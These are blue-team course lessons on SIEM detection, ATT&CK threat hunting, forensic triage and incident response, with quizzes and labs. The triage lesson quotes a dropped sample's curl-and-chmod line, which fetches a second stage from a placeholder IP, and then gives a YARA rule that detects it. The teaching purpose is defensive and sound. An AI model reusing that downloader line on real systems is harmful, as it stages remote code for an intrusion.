@@ blue-siem | Logs, SIEM and detection as code | 16
So far this course has mostly attacked. The blue team defends, and its core loop is simple to say and hard to do: collect the evidence, turn it into alerts you can trust, hunt for what the alerts miss, and respond. This module is that loop. We start where every defence starts: the logs.

## The problem, and why it matters

Most breaches are not found by a clever tool. They are found, late, in logs that had the evidence all along, because nobody was looking or the alert was buried. The time between break-in and discovery is called [[dwell time]], and when it is measured in weeks an attacker has time to spread, steal and settle in. The defender's job is to shrink that number.

Two failures make long dwell time possible. First, logs that live only on the breached host: an attacker with root simply deletes them. Second, logs that are collected but never turned into a signal a human sees in time.

## How it works inside: a SIEM

A [[SIEM]] (Security Information and Event Management) is the central nervous system. Every host, server and service ships its logs to it in real time, so evidence survives even if the host is wiped. The SIEM normalises the different formats into common fields, stores them, and runs detection rules that raise alerts.

The single most important design choice is **ship logs off the host as they are written**. A log an attacker can edit is not evidence.

## Walkthrough: hunt a brute force, run for real

An SSH log holds thousands of lines. The question is never "read them all"; it is "ask the right question." Who failed to log in the most, and did they then succeed?

```text Real output from our sample auth.log
$ grep "Failed password" auth.log | awk '{print $(NF-5)}' | sort | uniq -c | sort -rn
     28 admin
      1 mira

$ grep "Accepted password" auth.log | grep 203.0.113.9
Mar 14 00:26:24 web1 sshd[2200]: Accepted password for admin from 203.0.113.9 port 41099 ssh2
```

Twenty-eight failures for `admin` from one address, then an **Accepted** from that same address. That pair, many failures followed by a success, is a brute force that worked. One failure for `mira` followed by a success is just a typo. The signal is in the correlation, not the single line.

## Detection as code: Sigma

Writing that query by hand, once, for one SIEM, does not scale. [[Sigma]] is a vendor-neutral YAML format for detections. You write the rule once; a converter turns it into each product's query language. This is **detection as code**: rules live in version control, get reviewed, and are tested against known-good and known-bad samples, exactly like software.

```text A Sigma rule, and what the converter really produced
detection:                              $ sigma convert -t splunk rule.yml
    sel:                                message="*Failed password*"
        message|contains: 'Failed password'
    condition: sel                      $ sigma convert -t lucene rule.yml
                                        message:*Failed\ password*
```

The same rule became a Splunk search and an Elasticsearch/Lucene query, with no hand translation. The public SigmaHQ repository ships thousands of community rules this way.

## Tuning: the fight against false positives

A detection that cries wolf is worse than none, because people stop reading it: [[alert fatigue]]. The brute-force rule must fire on 28 failures-then-success, not on `mira`'s single typo, so it needs a threshold (say, more than ten failures from one source inside five minutes, then a success) and an allow-list for expected noise like backup jobs and authorised scanners.

:::fix
- Ship every host's logs to a central SIEM as they are written, so an attacker who wipes a host cannot erase the evidence.
- Write detections as code (Sigma), keep them in version control, and test each against a known-bad and a known-good sample.
- Alert on correlation (many failures **then** a success), not single events.
- Keep an allow-list of expected noise, and tune thresholds, so real alerts are not lost to fatigue.
:::

:::weak
Logs you do not collect, or collect but never read, defend no one. The commonest "detection failure" is not a missing tool; it is an alert that fired into an inbox nobody watches, or a log that stayed on a host the attacker later wiped.
:::

{{lab:siem}}

```quiz
Q: What is dwell time?
- [ ] How long a server stays up
- [x] The time between an attacker breaking in and being detected
- [ ] The time a password lasts
- [ ] The time a scan takes
> Shrinking dwell time is a central goal of defence.

Q: Why ship logs off the host in real time?
- [ ] To save disk space
- [x] So an attacker who gains root and wipes the host cannot erase the evidence
- [ ] To make them load faster
- [ ] It is not necessary
> A log the attacker can edit is not evidence.

Q: In the walkthrough, what marked a brute force that worked?
- [ ] A single failed login
- [x] Many failures from one address followed by an Accepted from the same address
- [ ] A successful login alone
- [ ] A cron job
> The signal is the correlation, not any single line.

Q: What does Sigma give you?
- [ ] A firewall
- [x] A vendor-neutral detection written once and converted to each SIEM's query language
- [ ] An antivirus engine
- [ ] A password manager
> Detection as code: version-controlled, reviewed and tested.

Q: Why is a noisy detection dangerous?
- [ ] It uses too much CPU
- [x] Alert fatigue makes people ignore it, so real alerts are missed
- [ ] It cannot be converted
- [ ] It is always wrong
> Tune thresholds and allow-list expected noise.
```

:::challenge
On the lab, find the address behind the brute force, confirm it succeeded, and decide the one threshold that separates the attack from `mira`'s typo. Then write, in plain words, the Sigma condition you would ship and the one piece of expected noise you would allow-list.
:::

:::sources Prerequisites and sources
Prerequisites: [Logs and detection](#l-def-logs), [Pipes and text tools](#l-linux-text). About 90 minutes. Sources: the Sigma specification and the SigmaHQ rule repository, the MITRE ATT&CK framework, and, for dwell-time figures, the current Mandiant M-Trends and Verizon DBIR reports (the numbers change each year; read the latest edition rather than quoting an old one).
:::

@@ blue-hunt | Threat hunting with ATT&CK | 15
A SIEM alert tells you about attacks you already wrote a rule for. [[Threat hunting]] is the opposite stance: assume something got in that no rule caught, form a hypothesis about how, and go looking. To hunt well you need a shared language for attacker behaviour, and that language is MITRE ATT&CK.

## The pyramid of pain

Not all evidence is equal. An attacker can change a file hash in seconds and an IP address in minutes, but changing *how they work* is slow and expensive. David Bianco's "pyramid of pain" ranks indicators by how much it hurts the attacker when you detect on them:

```text From easy-to-change (bottom) to hard-to-change (top)
TTPs                 <- hardest to change: detect these and you really hurt them
Tools
Network/Host artifacts
Domain names
IP addresses
Hash values          <- trivial to change: least durable
```

A rule that matches one file hash ([[IOC]], an indicator of compromise) catches that one sample and nothing else. A rule that matches a *technique*, a [[TTP]] (tactic, technique, procedure), catches every attacker who works that way. Hunt for behaviour, not just artifacts.

## MITRE ATT&CK

[[MITRE ATT&CK|ATT&CK]] is a free, curated catalogue of real attacker techniques, grouped by tactic (the attacker's goal at each step). Each technique has an ID, a description, examples of groups that use it, and detection and mitigation advice. It gives blue and red teams one vocabulary.

Mapping the previous lesson's incident onto it:

| What we saw | ATT&CK tactic | Technique |
|---|---|---|
| 28 failed SSH logins, then success | Credential Access | Brute Force (T1110) |
| Commands run after login | Execution | Command and Scripting Interpreter (T1059) |
| A dropped script beaconing out | Command and Control | Application Layer Protocol (T1071) |
| Logs deleted on the host | Defense Evasion | Indicator Removal (T1070) |

Once an incident is mapped, you can ask the useful question: which other techniques do groups that use T1110 usually pair it with, and do we have detection for those?

## Hunting in practice

A hunt is hypothesis-driven. "If an attacker brute-forced SSH and got in, I would expect a new process tree under that session, maybe a download, maybe a new cron job or SSH key." Then you go to the data and look for exactly those, across every host, not just the one that alerted. A good hunt ends one of two ways: you find evil, or you turn the hunt into a new detection so the machine finds it next time.

:::weak
Hunting only for known IOCs (hashes, IPs from a feed) is "assume breach" theatre: it finds last week's attacker, not this week's. The durable hunts target techniques, which an attacker cannot cheaply change, and feed their results back into detection as code.
:::

:::fix
- Hunt from hypotheses about attacker behaviour, not just IOC feeds.
- Map every finding to ATT&CK so gaps in your detection become visible.
- Prefer detections high on the pyramid of pain (TTPs over hashes).
- Turn each successful hunt into a Sigma rule so it runs automatically next time.
:::

```quiz
Q: What is threat hunting?
- [ ] Waiting for alerts to fire
- [x] Assuming something got past your rules, forming a hypothesis, and actively looking for it
- [ ] Buying an antivirus
- [ ] Deleting old logs
> Hunting is the proactive counterpart to alerting.

Q: On the pyramid of pain, which is hardest for an attacker to change?
- [ ] A file hash
- [ ] An IP address
- [x] Their techniques (TTPs)
- [ ] A domain name
> Detect on behaviour and you really hurt them.

Q: What is MITRE ATT&CK?
- [ ] A firewall product
- [x] A free catalogue of real attacker techniques with a shared ID for each
- [ ] A password cracker
- [ ] A Linux distribution
> It gives attackers and defenders one vocabulary.

Q: Why map an incident onto ATT&CK?
- [ ] To make a nicer report only
- [x] To see which related techniques you lack detection for, and close the gaps
- [ ] It is required by law
- [ ] To slow the attacker
> Mapping turns findings into a coverage check.

Q: What is the difference between an IOC and a TTP?
- [ ] They are the same
- [x] An IOC is a changeable artifact (a hash, an IP); a TTP is how the attacker works, which is durable
- [ ] A TTP is a kind of password
- [ ] An IOC is a firewall rule
> Durable detection targets TTPs.
```

:::challenge
Take an attack you have done elsewhere in this course (SQL injection, SSRF, Kerberoasting) and map it to ATT&CK: name the tactic, find the technique ID, and write one detection idea for it. Then name one technique a real group pairs with it that you would hunt for next.
:::

:::sources Prerequisites and sources
Prerequisites: [Logs, SIEM and detection as code](#l-blue-siem). About 85 minutes. Sources: the MITRE ATT&CK website (tactics, techniques and detection advice), and David Bianco's "Pyramid of Pain." ATT&CK is updated regularly; use the current version for technique IDs.
:::

@@ blue-forensics | Forensics and triage | 15
When an alert fires, someone has to answer: what happened, how far did it spread, and what did it touch? Digital forensics is answering those questions from evidence, in a way that holds up. This lesson is triage: the fast, careful first look.

## The problem, and why it matters

The first responder usually does the most damage. Rebooting the machine to "clean it" destroys everything in memory, where live malware and keys often live. Opening the suspicious file runs it. Forensics has rules so that the act of investigating does not erase the answer.

## Order of volatility

Collect evidence from the most fleeting to the most durable, because the fleeting kind disappears first:

```text Order of volatility (collect top first)
CPU registers, cache          <- gone in nanoseconds
RAM (running processes, keys) <- gone at power off
network connections           <- gone quickly
disk (files, logs)            <- survives a reboot
backups, archives             <- most durable
```

This is why "pull the power to be safe" is often wrong: it throws away memory, the richest evidence. Capture RAM first (a memory image), then the disk.

## Triage a dropped file, without running it

A script was found at `/tmp/.update.sh`. You never execute an unknown sample on your own machine; you examine it statically. Everything below is real output from exactly that:

```text file, hash, strings, run for real
$ file update.sh
update.sh: POSIX shell script, ASCII text executable

$ sha256sum update.sh
7a32ec6c2a3e316073c3c5735f882206ed287dbe17fd1ea200e3fb291962f0aa  update.sh

$ strings update.sh | grep -E 'curl|base64|chmod|[0-9.]{7,}'
H=203.0.113.9
curl -s http://$H/b -o /tmp/.x && chmod +x /tmp/.x && echo "staged"
echo "YmVhY29uIGhvbWU=" | base64 -d
```

The hash is the file's fingerprint: you look it up in threat-intelligence feeds and use it to find copies on other hosts. The strings reveal the behaviour without running it: fetch a second stage from `203.0.113.9`, make it executable, and there is an encoded string. You decode that safely, off-host:

```text decode the embedded string without running the script
$ echo "YmVhY29uIGhvbWU=" | base64 -d
beacon home
```

A [[YARA]] rule turns this one sample into a family detector, and it matches for real:

```text a YARA rule that flags the family
rule staged_downloader {            $ yara drop.yar update.sh
  strings:                          staged_downloader update.sh
    $a = "curl -s http://"
    $b = "chmod +x /tmp/"           (rule name + file = a match)
    $c = "base64 -d"
  condition: 2 of them }
```

## The timeline, and chain of custody

File timestamps place the event: `stat` shows when the file was written and changed, which you line up against the login logs to build a story. And every piece of evidence needs a [[chain of custody]]: who collected it, when, its hash, and every hand it passed through, so it is trustworthy later. Hash the evidence on collection; if the hash still matches, it was not altered.

:::fix
- Capture memory before touching the disk; never reboot a machine you are investigating.
- Never run an unknown sample on your own machine; examine it statically (file, hashes, strings) or in an isolated sandbox.
- Hash every artifact on collection and keep a chain of custody.
- Turn one sample into a family detector with YARA, and search every host for the hash and the behaviour.
:::

:::weak
The instinct to "just reboot and reimage" feels like cleaning up, but it destroys the memory evidence and often the root-cause story, so the same attacker returns through the same hole. Preserve first, understand, then remediate.
:::

```quiz
Q: Why capture RAM before pulling the power?
- [ ] RAM is slower to read later
- [x] Memory holds live processes and keys that vanish at power off; it is the most volatile evidence
- [ ] To save the disk
- [ ] It is not important
> Collect from most volatile to least.

Q: Why examine an unknown sample with strings and hashes instead of running it?
- [ ] Running it is faster
- [x] Running it executes the malware; static examination reveals behaviour safely
- [ ] strings is more accurate than running
- [ ] You must always run it
> Only detonate in an isolated sandbox, never on your own host.

Q: What did the sample's strings reveal?
- [ ] Nothing
- [x] It downloads a second stage from an IP, makes it executable, and carries an encoded string
- [ ] The admin password
- [ ] A photo
> You decode the string off-host without executing the script.

Q: What does a YARA rule give you?
- [ ] A firewall
- [x] A reusable detector that matches a whole family of samples, not just one hash
- [ ] A password
- [ ] A memory image
> One sample becomes a family detector.

Q: What is chain of custody?
- [ ] A type of malware
- [x] A record of who handled each piece of evidence and when, with hashes, so it stays trustworthy
- [ ] A network protocol
- [ ] A backup schedule
> Hash on collection; a matching hash later proves it was not altered.
```

:::challenge
On a machine you own, drop a harmless text file, then practise the triage: `file`, `sha256sum`, `strings`, and a `stat` timeline. Write a three-line YARA rule that matches two strings unique to it, and run `yara` to confirm the match. Do not download or run anything from a real address.
:::

:::sources Prerequisites and sources
Prerequisites: [Pipes and text tools](#l-linux-text), [Logs, SIEM and detection as code](#l-blue-siem). About 85 minutes. Sources: the YARA documentation, the SANS digital-forensics reading room, and NIST SP 800-86 (Guide to Integrating Forensic Techniques into Incident Response). Analyse live malware only in an isolated lab.
:::

@@ blue-ir | Incident response | 14
Detection and forensics answer "what happened." Incident response is what you *do* about it, under pressure, without making it worse. It is mostly a process, decided in advance, so that nobody is improvising at 3am.

## The lifecycle

The widely used models (NIST SP 800-61, and the SANS "PICERL") describe the same loop:

```text The incident-response lifecycle
Preparation            <- before anything: logging, backups, a plan, practice
Detection & Analysis   <- confirm it is real, scope it
Containment            <- stop the spread without destroying evidence
Eradication            <- remove the foothold and the root cause
Recovery               <- restore clean systems, watch for return
Lessons Learned        <- fix what let it happen; improve the plan
```

Most of the value is in **Preparation**: the logs you already ship, the backups you already test, the runbook you already wrote. You cannot create those during the fire.

## Containment before eradication

The hardest judgement is the order. The instinct is to wipe the infected machine immediately. But if you eradicate before you understand, you lose the evidence of *how* they got in, and the attacker, who is often on several machines, simply comes back through the same hole.

Contain first: isolate the host from the network (so it cannot spread or phone home) while leaving it running (so memory survives for forensics). Then scope: find every affected machine. Only then eradicate everywhere at once, and rotate every credential that could have been stolen, because a single missed foothold or valid password undoes the whole response.

```text A common failure, and the fix
Wrong: reimage the one alerting host, call it done
       -> attacker still on three other hosts, returns in a week
Right: isolate -> scope all hosts -> eradicate everywhere at once
       -> rotate credentials -> watch for return
```

## After: lessons learned

The last step is the one teams skip and the only one that prevents a repeat. A blameless review asks what let the incident happen and what would have caught it sooner, and turns the answers into concrete changes: a new detection (as code), a closed hole, a faster runbook. An incident you do not learn from, you will have again.

:::fix
- Invest in preparation: real-time central logging, tested backups, a written runbook, and practice drills.
- Contain before you eradicate: isolate the host from the network but keep it running for memory forensics.
- Scope the whole estate before eradicating, then eradicate everywhere at once and rotate all credentials that may be exposed.
- Run a blameless post-incident review and turn every lesson into a concrete change (a detection, a patch, a process fix).
:::

:::weak
Eradicating before scoping is the classic mistake: it tips off the attacker, destroys the root-cause evidence, and leaves the other footholds in place, so the same actor returns. Speed feels like progress; understanding is progress.
:::

```quiz
Q: Which phase holds most of the value in incident response?
- [ ] Eradication
- [x] Preparation: the logging, backups, plan and practice you set up beforehand
- [ ] Recovery
- [ ] Lessons learned
> You cannot build those during the fire.

Q: Why contain before eradicating?
- [ ] Eradication is slower
- [x] Eradicating first destroys evidence of how they got in and leaves other footholds, so the attacker returns
- [ ] Containment removes the malware
- [ ] It is required by law
> Isolate and scope first, then eradicate everywhere at once.

Q: Why isolate a host from the network but keep it powered on?
- [ ] To keep using it normally
- [x] It stops spread and C2 while preserving memory evidence that power-off would destroy
- [ ] To let the attacker continue
- [ ] Power has no effect
> Containment and forensics at the same time.

Q: Why eradicate on all hosts at once and rotate credentials?
- [ ] For tidiness
- [x] A single missed foothold or a valid stolen password lets the attacker straight back in
- [ ] To use more staff
- [ ] It is optional
> Scope fully first so "everywhere at once" is actually everywhere.

Q: What is the point of a blameless post-incident review?
- [ ] To find who to fire
- [x] To find what let it happen and turn each lesson into a concrete change, so it does not recur
- [ ] To close the ticket
- [ ] Nothing
> The step teams skip is the one that prevents the repeat.
```

:::challenge
Write a one-page incident runbook for a single scenario (say, "a server is beaconing to an unknown address"). List, in order, the first five actions, who does each, which evidence to preserve before containment, and the credentials you would rotate. Keep it short enough to actually use at 3am.
:::

:::sources Prerequisites and sources
Prerequisites: [Forensics and triage](#l-blue-forensics). About 80 minutes. Sources: NIST SP 800-61 (Computer Security Incident Handling Guide) and the SANS incident-handling process (PICERL). Adapt any public runbook to your own systems before relying on it.
:::
